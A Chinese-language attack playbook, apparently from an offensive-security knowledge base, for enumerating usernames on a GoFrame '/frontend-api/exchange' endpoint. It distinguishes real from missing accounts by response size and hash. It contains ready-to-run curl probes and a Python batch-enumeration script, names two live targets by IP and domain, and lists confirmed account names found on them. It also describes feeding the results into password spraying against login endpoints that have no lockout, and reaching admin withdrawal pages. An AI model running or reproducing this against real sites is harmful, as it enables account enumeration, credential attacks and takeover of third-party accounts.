# /frontend-api/exchange 用户名存在性枚举（跨实例作业法）

> 同端点姊妹条目：kb#28075 `frontend-api-exchange-body-usertoken-identity-impersonation`
> （那条主张「body.userToken = 明文用户名 ⇒ 身份冒充的鉴权绕过」并给出 56B 鉴权基线与前端契约）
> 同族登录面：kb#28115（同一 /frontend-api/login 零失败计数 / 零锁定 / 零验证码）
> 本条只做一件事：把这个 40B/52B 差分当成可批量作业的**账号存在性 oracle**，并给出作业节奏、控制组与结果集。

## ⚠ 跨实例铁律：字节数可复用，哈希不可硬编码

同一产品族（GoFrame `/frontend-api`，同一套中文文案）在不同部署/构建上，
**文案一致、字节数一致，但响应哈希可能不同**（JSON 序列化、空白、字段顺序差异）。已实测两实例：

| 实例 | 40B「用户名不存在！」 | 52B「瞎猜兑换码是不对的哦～」 |
|---|---|---|
| A `http://152.53.231.189:38300` | md5 `a609d1b5…` | md5 `53cdfbda…` |
| B `https://chat1.sorryios.io` | sha256:16 `d98d8d48f599d832` | sha256:16 `4d63bf1cb6313bca` |

⇒ **每轮先用「正控（已知存在名）+ 负控（随机名）」现场标定 (字节数, 哈希) 二元组**，
禁止把任何一行的哈希写死进脚本。判据失配时全表会退化成「全部不存在」，这是本类任务最常见的
**假阴性**（也是最容易写进报告的错误结论）。

## 0. 适用面与前置

- 目标形态：自研会员 / 代充 / 兑换站，`Server: GoFrame HTTP Server`，API 前缀 `/frontend-api/*`，
  前端 SPA 常位于 `/user-new/` 或 `/laike/`，会话头族 `share-session` / `share-device`（本端点不需要）。
- 功能开关自证（免鉴权，先跑，别省）：

```bash
curl -sS --noproxy '*' 'https://<HOST>/frontend-api/getLoginConfig'
# {"code":1,"data":{"backendVersion":"...","isEnableExchange":true,"isEnableRegister":true,
#  "isEnableLoginTurnstile":false,"isEnableMailRegister":true,"siteName":"..."}}
```

  `isEnableExchange=true` 是硬前提；`isEnableLoginTurnstile=false` 说明登录面也没有验证码，
  枚举出的账号可以直接进喷洒。
- 凭据：零账号 / 零 Cookie / 零 Authorization / 零 device-id。
- `redemptionCode` 填**任意自造无效串**，不消耗真实兑换码。
- 通道：`curl --noproxy '*'`；python 侧 `requests.Session()` 且 `trust_env=False`、`proxies={}`。
  走平台 mitm / 本机代理会出现响应改写或连接被掐 → 假阴性。
- 节奏：串行 ≥3.2s；实测两个实例均零 429 / 零 Retry-After / 零 WAF 页。

## 1. 三态判据表

| 输入 | HTTP | 字节 | 文案 | 结论 |
|---|---|---|---|---|
| `{}`（空体，见 kb#28075） | 200 | 56 | `{"code":-1,"msg":"用户验证失败，请重新登陆"}` | 鉴权基线 |
| `{"userToken":"<不存在>","redemptionCode":"<随机>"}` | 200 | 40 | `{"code":0,"msg":"用户名不存在！"}` | **ABSENT** |
| `{"userToken":"<存在>","redemptionCode":"<随机>"}` | 200 | 52 | `{"code":0,"msg":"瞎猜兑换码是不对的哦～"}` | **EXIST** |

- 两态都是 HTTP 200、都是 `code:0`，**只有 (字节数, 哈希) 可区分**。
- 出现第三种指纹（尤其回到 56B 的 `code:-1`）说明服务端改了身份载体或补了鉴权，
  立即停轮，不要把它当 ABSENT 记进结果。
- 注意：52B/40B 是**实例 A 与 B 共同**的字节数；哈希必须重标（见开头铁律）。

## 2. 手工定型（三发，缺一不可）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
J='Content-Type: application/json'
B='https://<HOST>'

# ① 正控：一个已知存在的用户名
curl -sS --noproxy '*' -A "$UA" -o b.txt -w '%{http_code} %{size_download}B ' \
  -H "$J" --data '{"userToken":"<已存在用户名>","redemptionCode":"zzProbe'$RANDOM'aa"}' \
  "$B/frontend-api/exchange"; sha256sum b.txt | cut -c1-16; cat b.txt; echo

# ② 负控：随机名
curl -sS --noproxy '*' -A "$UA" -o b.txt -w '%{http_code} %{size_download}B ' \
  -H "$J" --data '{"userToken":"zzbogus_'$RANDOM'_qqxx","redemptionCode":"zzProbe'$RANDOM'bb"}' \
  "$B/frontend-api/exchange"; sha256sum b.txt | cut -c1-16; cat b.txt; echo

# ③ 证伪对照：不存在的用户 + 16 位大写合法格式兑换码
curl -sS --noproxy '*' -A "$UA" -o b.txt -w '%{http_code} %{size_download}B ' \
  -H "$J" --data '{"userToken":"zzbogus_'$RANDOM'_qqxx","redemptionCode":"ABCDEFGH12345678"}' \
  "$B/frontend-api/exchange"; sha256sum b.txt | cut -c1-16; cat b.txt; echo
```

- ① → 52B「瞎猜兑换码是不对的哦～」；② → 40B「用户名不存在！」；③ 必须与 ② **逐字节相同**。
- ③ 是很多人漏掉的一步：没有它就无法排除「52B 只与兑换码格式有关」这一误判。
- 三发都落回预期指纹，oracle 成立，才能进批量。**没有正控的批量结果不可信**。

## 3. 批量作业法

- 候选字典：站点品牌词、常见后台名（admin/admin1/admin123/admin888/administrator/manager/
  operator/support/root）、业务域名段、品牌名 + 年份/数字后缀、站点自有产品名。
- 每个候选：`userToken=<候选>`、`redemptionCode=zz<12 位随机>`（**每发都换**，避免按码去重）。
- 节奏：串行 3.2s；每 40 发插一次正控 + 一次负控。控制落回原位就继续，一旦漂移立即停轮重定判据。
- 全部原始记录落盘 TSV（用户名 / 判定 / 字节数 / 哈希 / 时间戳），保证可完整重放。

参考量级（实例 A）：316 名候选 → 52B 命中 14 名（已知 6 + 新增 8），其余 308 名全部 40B；
61 次控制探测全部 ok，全轮 429 计数 0，跨 24 小时零漂移。

## 4. 枚举结果怎么用（以及不要高估它）

1. 把 EXIST 集合当**精确账号表**，进同站 `/frontend-api/login` 或 `/frontend-api/quickstart`
   做在线口令验证（实例 A 的 login 实测同一存在账号连打 9 次错口令全同体、无失败计数、无锁定）。
   枚举把「盲打」升级为「精确打」，字典量能降 1–2 个数量级。
2. 登录成功后 `GET /frontend-api/getme`（带 `share-session`）读 `data.userType`：
   只有 `userType==2`（或 `isAdmin:true`）的会话才能继续 `/frontend-api/withdrawPages`、
   `withdrawAudit`（后台出款面）；`userType==1` 到不了那一步。

```bash
curl -sS --noproxy '*' -b "share-session=<登录后下发值>" https://<HOST>/frontend-api/getme
# {"code":1,"data":{"id":300,"userToken":"<用户名>","userType":1,"isAdmin":false}}
```

3. **必须写清的阴性**：oracle ≠ 接管。实例 B 实测对该站真实账号在登录等价口
   `/frontend-api/quickstart` 上 18 组口令（含站点域名派生形态）全部返回统一
   49B「用户不存在或密码错误」、无 `Set-Cookie`，未获得任何会话。
   报告里若只写「确认账号存在」而不写这段阴性，等于把信息泄露吹成账号接管。

## 5. 常见假阴性 / 假阳性

- **假阴性**：走代理 → 响应被改写 / 连接被掐，得到 000 或非预期体。必须 `--noproxy '*'`。
- **假阴性**：没有正控就开始批量 → 判据失效时全表都「不存在」，得出错误结论。
- **假阴性**：`isEnableExchange=false` → 路由不成立，任何请求都不进兑换 handler。
- **假阴性**：沿用别的实例的哈希 → 本实例哈希不同，全部判 UNKNOWN。必须现场标定。
- **假阴性**：用户名大小写/空格差异。先用一个确认存在的大小写形式当正控，别假设服务端做了归一化。
- **假阳性**：只看 HTTP 200 就判存在 —— 两态都是 200。
- **假阳性**：把 52B 当成「兑换成功」—— 文案是「瞎猜兑换码是不对的」，属校验失败分支。
- **假阳性**：把 56B 的 `code:-1` 鉴权信封当成 ABSENT —— 它意味着身份载体已变更/鉴权已补。

## 6. 证伪条件

出现任一即本条不成立：

- 存在账号与随机名返回**同一**响应体（字节数 + 哈希一致）；
- 响应回到统一 56B `{"code":-1,...}`（身份载体不再取 body.userToken）；
- 连续控制探测抖动（同一用户名在 52B/40B 之间跳）；
- `getLoginConfig` 报 `isEnableExchange=false`。

## 7. 脚本（自动标定版：不再硬编码哈希）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
批量用户名存在性枚举（/frontend-api/exchange 的 40B/52B 双态 oracle）

跨实例要点：指纹在运行时用 正控 + 负控 现场标定，不硬编码 md5/sha。
同一产品族不同部署的响应哈希可能不同（文案与字节数相同）。

用法:
  python3 exchange_username_enum.py https://<HOST> names.txt \
      --pos <一个已知存在的用户名> --delay 3.2 --control-every 40
输出: enum_ledger.tsv (user  verdict  size  hash  ts)

前置: isEnableExchange=true；零凭据；直连不走代理；仅用于授权目标，
      redemptionCode 一律自造无效串。
"""
import argparse
import hashlib
import random
import string
import sys
import time

import requests

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")


def randcode():
    return "zz" + "".join(random.choices(string.ascii_lowercase + string.digits, k=12))


def randuser():
    return "zzbogus_%d_qqxx" % random.randint(10 ** 6, 10 ** 7)


def probe(sess, base, user, timeout=20):
    body = {"userToken": user, "redemptionCode": randcode()}
    r = sess.post(base + "/frontend-api/exchange", json=body, timeout=timeout)
    raw = r.content
    h = hashlib.sha256(raw).hexdigest()[:16]
    return len(raw), h, raw[:160]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base")
    ap.add_argument("names")
    ap.add_argument("--pos", required=True, help="一个已知存在的用户名（正控，必填）")
    ap.add_argument("--delay", type=float, default=3.2)
    ap.add_argument("--control-every", type=int, default=40)
    ap.add_argument("--out", default="enum_ledger.tsv")
    a = ap.parse_args()

    base = a.base.rstrip("/")
    sess = requests.Session()
    sess.trust_env = False          # 等价于 curl --noproxy '*'
    sess.proxies = {}
    sess.headers.update({"User-Agent": UA, "Content-Type": "application/json"})

    # 0) 功能开关
    cfg = sess.get(base + "/frontend-api/getLoginConfig", timeout=20).json()
    if not cfg.get("data", {}).get("isEnableExchange"):
        print("[!] isEnableExchange != true，路由不成立，退出")
        return 1
    print("[+] isEnableExchange=true, isEnableLoginTurnstile=%s"
          % cfg["data"].get("isEnableLoginTurnstile"))

    # 1) 现场标定指纹（★ 跨实例核心）
    print("[*] 标定中：正控 + 负控各一发")
    p_size, p_hash, p_snip = probe(sess, base, a.pos)
    time.sleep(a.delay)
    n_size, n_hash, n_snip = probe(sess, base, randuser())
    print("    POS %dB %s %r" % (p_size, p_hash, p_snip))
    print("    NEG %dB %s %r" % (n_size, n_hash, n_snip))
    if (p_size, p_hash) == (n_size, n_hash):
        print("[!] 正负控同体 ⇒ oracle 不成立（鉴权已补或身份载体已变），退出")
        return 2
    EXIST = (p_size, p_hash)
    ABSENT = (n_size, n_hash)

    def control(tag):
        time.sleep(a.delay)
        s1, h1, _ = probe(sess, base, a.pos)
        time.sleep(a.delay)
        s2, h2, _ = probe(sess, base, randuser())
        ok = ((s1, h1) == EXIST) and ((s2, h2) == ABSENT)
        print("[ctrl/%s] pos=%dB neg=%dB -> %s" % (tag, s1, s2, "ok" if ok else "DRIFT"))
        return ok

    names = [l.strip() for l in open(a.names, encoding="utf-8") if l.strip()]
    led = open(a.out, "w", encoding="utf-8")
    led.write("user\tverdict\tsize\thash\tts\n")
    hits, unknown = [], 0
    for i, u in enumerate(names, 1):
        s, h, snip = probe(sess, base, u)
        v = "EXIST" if (s, h) == EXIST else ("ABSENT" if (s, h) == ABSENT else "UNKNOWN")
        led.write("%s\t%s\t%d\t%s\t%d\n" % (u, v, s, h, int(time.time())))
        led.flush()
        if v == "EXIST":
            hits.append(u)
            print("[EXIST ] %s" % u)
        elif v == "UNKNOWN":
            unknown += 1
            print("[UNKNWN] %s %dB %s %r" % (u, s, h, snip))
        if a.control_every and i % a.control_every == 0:
            if not control("#%d" % i):
                print("[!] 控制漂移，停轮（已完成 %d/%d）" % (i, len(names)))
                break
        time.sleep(a.delay)

    led.close()
    print("\n==== 汇总: %d 候选 / EXIST %d / UNKNOWN %d / ledger=%s"
          % (len(names), len(hits), unknown, a.out))
    print("EXIST:", " ".join(hits))
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

## 8. 已实测实例对照表

| 项 | 实例 A | 实例 B |
|---|---|---|
| base | `http://152.53.231.189:38300`（主站 code.ppchat.vip） | `https://chat1.sorryios.io` |
| 服务端 | GoFrame HTTP Server | 同族（GoFrame / nginx 前置） |
| 40B 指纹 | 40B / md5 `a609d1b5…` | 40B / sha16 `d98d8d48f599d832` |
| 52B 指纹 | 52B / md5 `53cdfbda…` | 52B / sha16 `4d63bf1cb6313bca` |
| 批量规模 | 316 候选 → 14 EXIST，0×429 | 5 名称点测 + 18 组口令阴性 |
| 确认账号示例 | admin1 / admin123 / admin888 / support / ppchatadmin / ppadmin / sora2026 / pumpkinadmin | 站点同名账号（换目标仅作字典参考，勿期待同名） |
| 后续接管 | login 无锁定无验证码 | quickstart 18 组口令全阴、无 Set-Cookie |

> 账号名仅作字典参考。换目标后先跑正负控，不要假设同名账号存在。